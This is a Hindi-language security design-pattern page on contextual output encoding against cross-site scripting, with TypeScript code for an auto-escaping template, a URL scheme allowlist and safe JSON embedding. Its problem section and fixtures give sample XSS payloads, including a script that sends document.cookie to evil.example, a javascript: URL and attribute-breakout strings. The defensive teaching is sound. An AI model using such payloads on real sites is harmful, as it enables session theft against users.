---
title: आउटपुट एन्कोडिंग
slug: आउटपुट-एन्कोडिंग
category: security
kind: pattern
summary: अविश्वसनीय डेटा को उस सटीक संदर्भ के लिए encode करें जिसमें यह लिखा जाता है (HTML पाठ, attribute, URL, JavaScript, CSS), output के क्षण पर, ताकि एक interpreter इसे कभी केवल डेटा के रूप में ही मान सके।
aliases:
  - आउटपुट एन्कोडिंग
  - संदर्भगत आउटपुट एन्कोडिंग
  - आउटपुट एस्केपिंग
  - संदर्भगत स्वचालित एस्केपिंग
  - Output Encoding
  - Contextual Output Encoding
  - Output Escaping
  - Contextual Auto-Escaping
tags:
  - xss
  - injection
  - owasp
  - web
related:
  - इनपुट-वैलिडेशन
  - पैरामीटराइज़्ड-क्वेरी
  - टेम्पलेट-व्यू
  - डिफ़ेंस-इन-डेप्थ
  - डिफ़ॉल्ट-रूप-से-सुरक्षित
  - सैंडबॉक्स
---
# आउटपुट एन्कोडिंग

## सारांश

Output encoding अविश्वसनीय डेटा को एक ऐसे रूप में बदलता है जिसे प्राप्त करने वाला interpreter (एक browser का HTML parser, एक URL parser, एक JavaScript engine) शाब्दिक पाठ के रूप में प्रदर्शित या संग्रहीत करेगा और कभी कोड के रूप में execute नहीं करेगा। encoding सटीक output संदर्भ पर निर्भर करता है, और यह output के बिंदु पर होता है, डेटा के आने पर नहीं। यह [cross-site scripting](https://en.wikipedia.org/wiki/Cross-site_scripting) (XSS) के विरुद्ध प्राथमिक बचाव है और किसी भी पाठ-आधारित भाषा में injection के विरुद्ध एक सामान्य तकनीक है।

## अन्य नाम

संदर्भगत आउटपुट एन्कोडिंग (contextual output encoding), आउटपुट एस्केपिंग (output escaping), संदर्भगत स्वचालित एस्केपिंग (contextual auto-escaping, जब एक template engine इसे आपके लिए करता है)।

## उद्देश्य

जब भी आप दूसरे interpreter के लिए पाठ बनाते हैं, कोड और डेटा के बीच की सीमा अक्षुण्ण रखें, हर अविश्वसनीय मान को इस तरह रूपांतरित करके कि यह उस document, command, या expression की संरचना नहीं बदल सके जिसमें यह अंतर्निहित है।

## समस्या

एक store का उत्पाद पृष्ठ लें जो ग्राहक समीक्षाएँ दिखाता है। हर समीक्षा में एक प्रदर्शन नाम, एक star rating, एक body, और समीक्षक की अपनी site का एक वैकल्पिक link है। पहला template strings जोड़ता है:

```typescript
const card = `<div class="review"><a href="${review.website}">${review.author}</a><p>${review.body}</p></div>`;
```

एक समीक्षक `<script>fetch('https://evil.example/?c='+document.cookie)</script>` वाली एक body post करता है। पृष्ठ खोलने वाला हर ख़रीदार अब हमलावर की script आपके origin के अंदर चलाता है, अपने session, अपनी cart, और किसी भी पृष्ठ तक पहुँच के साथ जिस तक वे पहुँच सकते हैं। एक दूसरा समीक्षक अपनी website को `javascript:alert(document.domain)` पर सेट करता है, जो तब चलता है जब कोई नाम पर click करता है। एक तीसरा प्रदर्शन नाम `" onmouseover="stealCart()` उपयोग करता है, attribute से बाहर निकलते हुए।

टीम की पहली प्रतिक्रिया समीक्षाएँ सहेजे जाने पर `<script>` tags हटाने की है। हमलावर `<img src=x onerror=...>` पर चले जाते हैं। फिर टीम कोण कोष्ठक हटाती है, और एक समीक्षक शिकायत करता है कि “I <3 this kettle” “I 3 this kettle” बन गया। वही समीक्षाएँ एक JSON API, एक email digest, और एक CSV export को भी जाती हैं, जिनमें से हर एक के अलग ख़तरनाक वर्ण हैं। इनपुट पर छानना उन सभी जगहों को नहीं जान सकता जहाँ डेटा जाएगा।

## संदर्भ और प्रभावी कारक

- **डेटा और कोड एक चैनल साझा करते हैं।** HTML, SQL, shell commands, और URLs सभी पाठ हैं जहाँ संरचना विशेष वर्णों से चिह्नित होती है। उन वर्णों वाला कोई भी मान संरचना बदल सकता है।
- **ख़तरा संदर्भ पर निर्भर है।** एक दोहरा उद्धरण चिह्न HTML पाठ में हानिरहित है और एक दोहरे-उद्धृत attribute के अंदर घातक। एक colon एक path में हानिरहित है और एक URL की शुरुआत में ख़तरनाक।
- **एक मान कई outputs में जाता है।** वही समीक्षा body HTML, JSON, email, और CSV में पहुँचती है। केवल वह कोड जो हर output लिखता है उसके नियम जानता है।
- **वैध डेटा में विशेष वर्ण होते हैं।** नामों में apostrophes हैं, समीक्षाओं में ampersands और कोण कोष्ठक हैं, और आपको उन्हें संरक्षित करना होगा।
- **developers भूल जाते हैं।** एक बचाव जो हर interpolation पर एक फ़ंक्शन बुलाना याद रखने पर निर्भर है अंततः छूट जाएगा।
- **कुछ output को markup की अनुमति देनी होगी।** एक rich-text editor जान-बूझकर HTML उत्पन्न करता है, और इसे encode करना इसे तोड़ देगा।

## समाधान

उस बिंदु पर जहाँ अविश्वसनीय डेटा एक संरचित output में लिखा जाता है, उस सटीक संदर्भ के लिए encoder लागू करें। encoder संदर्भ में अर्थपूर्ण वर्णों को एक निष्क्रिय प्रतिनिधित्व से बदलता है: HTML में `<` `&lt;` बन जाता है, एक URL घटक में एक space `%20` बन जाता है, एक JavaScript string में एक दोहरा उद्धरण चिह्न `\u0022` बन जाता है। interpreter प्रतिनिधित्व को वापस मूल वर्ण में decode करता है और इसे डेटा के रूप में मानता है।

मुख्य HTML संदर्भ, OWASP XSS Prevention Cheat Sheet का अनुसरण करते हुए, हैं:

- **HTML body पाठ**: `& < > " '` को [character entity references](https://en.wikipedia.org/wiki/Character_encodings_in_HTML) के रूप में encode करें।
- **उद्धृत HTML attribute मान**: वही समूह, और attribute को हमेशा उद्धृत करें।
- **URL घटक** (एक query parameter मान): `encodeURIComponent` से [percent-encode](https://en.wikipedia.org/wiki/Percent-encoding) करें। एक उपयोगकर्ता से पूरे URL की scheme को भी एक अनुमति-सूची (`https:`, `mailto:`) के विरुद्ध जाँचना होगा, क्योंकि encoding `javascript:` को सुरक्षित नहीं बनाता।
- **JavaScript डेटा**: JSON में serialize करें और `<`, `>`, `&`, और पंक्ति विभाजकों U+2028 और U+2029 को escape करें, फिर इसे एक non-executable `<script type="application/json">` block से पढ़ें।
- **CSS**: अविश्वसनीय डेटा को style संदर्भों में रखने से बचें; जब अपरिहार्य हो, मानों की एक सख़्त अनुमति-सूची उपयोग करें।

कुछ संदर्भ अविश्वसनीय डेटा के लिए कभी सुरक्षित नहीं होते चाहे आप इसे कैसे भी encode करें: एक `<script>` body के अंदर कोड के रूप में, event handler attributes में, tag या attribute नामों में, और HTML टिप्पणियों में। उन्हें डिज़ाइन से बाहर करें।

प्रतिभागी हैं:

- **अविश्वसनीय मान**: कुछ भी जो आपके कोड में एक स्थिरांक के रूप में उत्पन्न नहीं हुआ, आपके अपने डेटाबेस के डेटा सहित।
- **Output संदर्भ**: व्याकरण स्थिति जहाँ मान उतरता है।
- **Encoder**: उस संदर्भ के लिए विशिष्ट एक फ़ंक्शन।
- **Renderer**: template या builder जो हर मान का संदर्भ जानता है और मेल खाने वाला encoder लागू करता है, आदर्श रूप से स्वचालित रूप से।

Output encoding [पैरामीटराइज़्ड क्वेरी](../पैरामीटराइज़्ड-क्वेरी/) का एक चचेरा भाई है। दोनों डेटा को कोड बनने से रोकते हैं। एक parameterized query डेटा को एक अलग चैनल पर भेजती है इसलिए कोई encoding ज़रूरी नहीं; output encoding वह है जो आप तब करते हैं जब कोई अलग चैनल मौजूद नहीं, क्योंकि output स्वरूप एक अकेली string है। यह [इनपुट वैलिडेशन](../इनपुट-वैलिडेशन/) से भी अलग है, जो तय करता है कि आप कौन सा डेटा स्वीकार करते हैं, और HTML sanitization से, जो जान-बूझकर कुछ markup रखता है और बाक़ी हटाता है।

## संरचना

```mermaid
flowchart LR
    DB[(Reviews DB)] -- raw text --> R[Renderer]
    R -- text context --> E1[HTML text encoder]
    R -- attribute context --> E2[Attribute encoder]
    R -- URL context --> E3[Scheme check and URL encoder]
    R -- script data --> E4[JSON serializer with escaping]
    E1 --> Page[HTML page]
    E2 --> Page
    E3 --> Page
    E4 --> Page
    DB -- raw text --> API[JSON API serializer]
    DB -- raw text --> CSV[CSV exporter with formula escaping]
```

डेटाबेस मूल पाठ को अपरिवर्तित संग्रहीत करता है। हर output पथ लिखते समय अपना encoding लागू करता है। HTML renderer प्रति interpolation एक encoder चुनता है, JSON API अपने serializer पर निर्भर है, और CSV exporter spreadsheet formula injection से बचाव करता है। कोई पथ यह नहीं मानता कि दूसरे ने पहले ही डेटा को सुरक्षित बना दिया।

## उदाहरण

सबसे सुरक्षित दृष्टिकोण एक template तंत्र है जो डिफ़ॉल्ट रूप से encode करता है, ताकि भूलना असंभव हो और बाहर निकलना दृश्यमान हो। यह TypeScript tagged template हर interpolated मान को अविश्वसनीय पाठ मानता है जब तक यह पहले से उसी module द्वारा उत्पन्न एक `SafeHtml` मान न हो।

```typescript
const SAFE = Symbol("SafeHtml");

export interface SafeHtml { readonly [SAFE]: true; readonly value: string }

const trusted = (value: string): SafeHtml => ({ [SAFE]: true, value });
const isSafe = (v: unknown): v is SafeHtml => typeof v === "object" && v !== null && SAFE in v;

const HTML_ESCAPES: Record<string, string> = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };

export function encodeHtml(text: string): string {
  return text.replace(/[&<>"']/g, (ch) => HTML_ESCAPES[ch]!);
}

type Interpolation = string | number | SafeHtml | readonly SafeHtml[] | null | undefined;

export function html(strings: TemplateStringsArray, ...values: Interpolation[]): SafeHtml {
  let out = strings[0]!;
  values.forEach((v, i) => {
    if (Array.isArray(v)) out += v.map((item: SafeHtml) => item.value).join("");
    else if (isSafe(v)) out += v.value;
    else if (v !== null && v !== undefined) out += encodeHtml(String(v));
    out += strings[i + 1]!;
  });
  return trusted(out);
}

// URLs from users: allowlist the scheme, then encode for the attribute.
export function safeUrl(raw: string, fallback = "#"): string {
  try {
    const url = new URL(raw);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : fallback;
  } catch {
    return fallback;
  }
}

// Data for client-side scripts: JSON in a non-executable block, with HTML-significant characters escaped.
export function jsonScript(id: string, data: unknown): SafeHtml {
  const json = JSON.stringify(data)
    .replace(/</g, "\\u003c").replace(/>/g, "\\u003e").replace(/&/g, "\\u0026")
    .replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  return trusted(`<script type="application/json" id="${encodeHtml(id)}">${json}</script>`);
}
```

समीक्षा पृष्ठ अब सामान्य templating की तरह पढ़ता है। हर मान encode होता है जब तक एक programmer जान-बूझकर एक `SafeHtml` पास न करे, और एक पाने का एकमात्र तरीक़ा `html` या `jsonScript` के ज़रिए है। `safeUrl` द्वारा लौटाया URL अभी भी एक सादी string है, इसलिए `html` इसे attribute के लिए भी encode करता है।

```typescript
interface Review { id: string; author: string; rating: 1 | 2 | 3 | 4 | 5; body: string; website?: string }

function reviewCard(r: Review): SafeHtml {
  const name = r.website
    ? html`<a href="${safeUrl(r.website)}" rel="nofollow ugc noopener">${r.author}</a>`
    : html`<span>${r.author}</span>`;
  return html`<article class="review" data-review-id="${r.id}">
    <header>${name} rated it ${r.rating} of 5</header>
    <p>${r.body}</p>
  </article>`;
}

function reviewsSection(productSku: string, reviews: Review[]): string {
  return html`<section aria-label="Reviews for ${productSku}">
    ${reviews.map(reviewCard)}
    ${jsonScript("review-data", { sku: productSku, count: reviews.length })}
  </section>`.value;
}

const page = reviewsSection("KETTLE-01", [
  { id: "r1", author: "Dana O'Neil", rating: 5, body: "I <3 this kettle & so does my cat", website: "https://dana.example" },
  { id: "r2", author: "\" onmouseover=\"stealCart()", rating: 1, body: "<img src=x onerror=alert(1)>", website: "javascript:alert(1)" },
]);
// The second review renders as harmless visible text, and its link points to "#".
```

client पर, JSON को `JSON.parse(document.getElementById("review-data")!.textContent!)` से पढ़ें और पाठ को `textContent` से डालें, कभी `innerHTML` से नहीं। `textContent` और `setAttribute` (सामान्य, गैर-URL attributes के लिए) जैसी DOM APIs सुरक्षित sinks हैं जिन्हें किसी मैनुअल encoding की ज़रूरत नहीं।

## कब उपयोग करें

- जब भी आप HTML, XML, URLs, CSS, या JavaScript बनाते हैं जिसमें कोई भी मान शामिल है जो आपके source code में एक शाब्दिक के रूप में नहीं लिखा गया।
- अपने डेटाबेस से डेटा render करते समय। संग्रहीत डेटा किसी बिंदु पर उपयोगकर्ताओं से आया, और stored XSS सबसे हानिकारक प्रकार है।
- emails, HTML से PDFs, Markdown, LDAP filters, CSV files, या log पंक्तियाँ उत्पन्न करते समय जिन्हें दूसरा उपकरण parse करेगा।
- एक template engine या UI framework चुनते समय। एक ऐसा चुनें जो डिफ़ॉल्ट रूप से encode करे और कच्चे output को स्पष्ट दिखाए।
- जब एक मान एक संदर्भ से दूसरे में जाता है, जैसे एक attribute के अंदर अंतर्निहित एक URL, जिसे सही क्रम में परतदार encoding चाहिए।

## कब उपयोग न करें

- SQL के लिए। [पैरामीटराइज़्ड क्वेरी](../पैरामीटराइज़्ड-क्वेरी/) उपयोग करें; SQL strings को हाथ से escape करना नाज़ुक है और डेटाबेस के वर्ण समूह और settings पर निर्भर है।
- shell commands के लिए जहाँ आप shell से बच सकते हैं। एक command string escape करने के बजाय process API को एक argument array पास करें।
- इनपुट समय पर। आते समय encoding संग्रहीत डेटा को दूषित करती है, एक संदर्भ के लिए encode करती है जबकि डेटा कई में जाता है, और दोहरे encoding (`&amp;amp;`) की ओर ले जाती है।
- उपयोगकर्ता-प्रदत्त rich HTML के लिए जिसे आप HTML के रूप में render करना चाहते हैं। एक HTML sanitizer उपयोग करें जो markup को parse करता है और केवल अनुमत elements और attributes रखता है, या इसे एक [सैंडबॉक्स](../सैंडबॉक्स/) जैसे एक sandboxed iframe में render करें।
- उन जगहों पर जहाँ DOM या एक framework पहले से मानों को पाठ मानता है (`textContent`, React के JSX पाठ children)। फिर से encode करना दृश्यमान entity codes उत्पन्न करता है।

## लाभ-हानि

| लाभ | हानि |
| --- | --- |
| injection को उस एकमात्र बिंदु पर निष्प्रभावी करता है जो संदर्भ जानता है | हर संदर्भ के अपने नियम हैं, और ग़लत encoder चुनना एक मौन bug है |
| भंडारण में मूल डेटा को ठीक संरक्षित करता है | हर output पथ को इसे लागू करना होगा; एक भूला पथ एक छेद है |
| स्वचालित-escaping templates सुरक्षित पथ को डिफ़ॉल्ट बनाते हैं | कच्चे-output बचाव द्वारों का सुविधा के लिए अत्यधिक उपयोग होता है |
| किसी भी स्रोत के डेटा के लिए काम करता है, आपके अपने डेटाबेस सहित | नेस्टेड संदर्भ (एक script में एक attribute में एक URL) ग़लत करना आसान है |
| run time पर सस्ता | जान-बूझकर अनुमत markup में मदद नहीं करता; sanitization एक अलग उपकरण है |

केंद्रीय तनाव output के क्षण पर सुविधा और सही होने के बीच है। मैनुअल encoding लचीला है और पहली बार विफल होता है जब कोई भूल जाता है। स्वचालित, संदर्भगत encoding डिफ़ॉल्ट रूप से सुरक्षित है और कभी-कभी निराशाजनक जब आपको कच्चा output चाहिए। स्वचालित प्रकार को प्राथमिकता दें, बचाव द्वार को ज़ोरदार बनाएँ (React इसे किसी कारण से `dangerouslySetInnerHTML` नाम देता है), और इसके हर उपयोग की समीक्षा करें।

## कार्यान्वयन संबंधी टिप्पणियाँ

- **संदर्भगत स्वचालित-escaping को प्राथमिकता दें।** engines जो template को parse करते हैं और हर interpolation का संदर्भ अनुमानित करते हैं (Go का `html/template`, Google के Closure Templates) वे ग़लतियाँ पकड़ते हैं जो एक अकेला HTML encoder छोड़ देता है।
- **attributes को हमेशा उद्धृत करें।** अनुद्धृत attribute मानों को एक space से तोड़ा जा सकता है, जिसे उद्धृत attributes के लिए एक entity encoder escape नहीं करता।
- **URL schemes सत्यापित करें।** `encodeURIComponent` एक घटक encode करता है; यह एक `javascript:` URL को रोकने के लिए कुछ नहीं करता। URL को parse करें और schemes की अनुमति-सूची बनाएँ।
- **ठीक एक बार encode करें।** डेटा को भंडारण में कच्चा रखें और output पर encode करें। अगर आप `&amp;amp;` देखते हैं, तो किसी ने दो बार encode किया।
- **CSV का ध्यान रखें।** `=`, `+`, `-`, या `@` से शुरू होने वाले मान spreadsheet formulas के रूप में चल सकते हैं। exports में उन्हें एक अकेले उद्धरण चिह्न से prefix करें या अन्यथा निष्प्रभावी करें।
- **एक browser बचाव जोड़ें।** एक सख़्त [Content Security Policy](https://en.wikipedia.org/wiki/Content_Security_Policy) और Trusted Types API क्षति को सीमित करते हैं जब encoding छूट जाती है। वे एक दूसरी परत हैं, प्रतिस्थापन नहीं।
- **शत्रुतापूर्ण fixtures से परखें।** गंदी strings का एक समूह रखें (उद्धरण चिह्न, कोण कोष्ठक, `javascript:` URLs, U+2028) और tests में हर template को उनके साथ render करें।

## ज्ञात उपयोग

- रिएक्ट, Angular, Vue, और Svelte interpolated मानों को डिफ़ॉल्ट रूप से पाठ मानते हैं और कच्चा HTML डालने के लिए एक स्पष्ट, विशिष्ट नाम वाली API माँगते हैं।
- गो का `html/template` package संदर्भगत स्वचालित-escaping करता है, प्रति interpolation HTML, attribute, URL, JavaScript, या CSS encoding चुनते हुए।
- जिंजा2 (जब autoescaping सक्षम हो, जैसा Flask HTML templates के लिए करता है), Twig, Ruby on Rails में ERB, और ASP.NET Core में Razor डिफ़ॉल्ट रूप से output escape करते हैं।
- ओवास्प Java Encoder project Java applications के लिए संदर्भ-विशिष्ट encoders देता है।
- क्रोमियम-आधारित browsers Trusted Types लागू करते हैं, जो policy लागू होने पर `innerHTML` जैसे ख़तरनाक DOM sinks को सादी strings अस्वीकार करवाता है।

## संबंधित पैटर्न

- [इनपुट वैलिडेशन](../इनपुट-वैलिडेशन/): जो प्रवेश करता है उसे संकीर्ण करता है; output encoding जो बाहर जाता है उसे निष्प्रभावी करता है। आपको दोनों चाहिए, और कोई दूसरे का स्थान नहीं लेता।
- [पैरामीटराइज़्ड क्वेरी](../पैरामीटराइज़्ड-क्वेरी/): डेटाबेस के लिए वही लक्ष्य, encoding के बजाय एक अलग डेटा चैनल से प्राप्त।
- [टेम्पलेट व्यू](../टेम्पलेट-व्यू/): प्रस्तुति पैटर्न जहाँ स्वचालित-escaping होता है।
- [डिफ़ॉल्ट रूप से सुरक्षित](../डिफ़ॉल्ट-रूप-से-सुरक्षित/): स्वचालित-escaping templates पाठ्यपुस्तक मामला हैं।
- [डिफ़ेंस इन डेप्थ](../डिफ़ेंस-इन-डेप्थ/): encoding को Content Security Policy और HTTP-only cookies के साथ जोड़ें।
- [सैंडबॉक्स](../सैंडबॉक्स/): विकल्प जब आपको अविश्वसनीय markup को markup के रूप में render करना ही है।

## संदर्भ और आगे पढ़ने के लिए

- OWASP Cheat Sheet Series, “Cross Site Scripting Prevention Cheat Sheet”। <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP Cheat Sheet Series, “DOM based XSS Prevention Cheat Sheet”। <https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>
- MITRE, “CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')”। <https://cwe.mitre.org/data/definitions/79.html>
- MITRE, “CWE-116: Improper Encoding or Escaping of Output”। <https://cwe.mitre.org/data/definitions/116.html>
- MDN Web Docs, “Trusted Types API”। <https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API>
- MDN Web Docs, “Content-Security-Policy”। <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy>
- Tim Berners-Lee, Roy Fielding, और Larry Masinter, “Uniform Resource Identifier (URI): Generic Syntax”, RFC 3986, 2005। <https://www.rfc-editor.org/rfc/rfc3986>
- Michal Zalewski, *The Tangled Web: A Guide to Securing Modern Web Applications*, No Starch Press, 2011।
- Wikipedia, “Cross-site scripting”। <https://en.wikipedia.org/wiki/Cross-site_scripting>
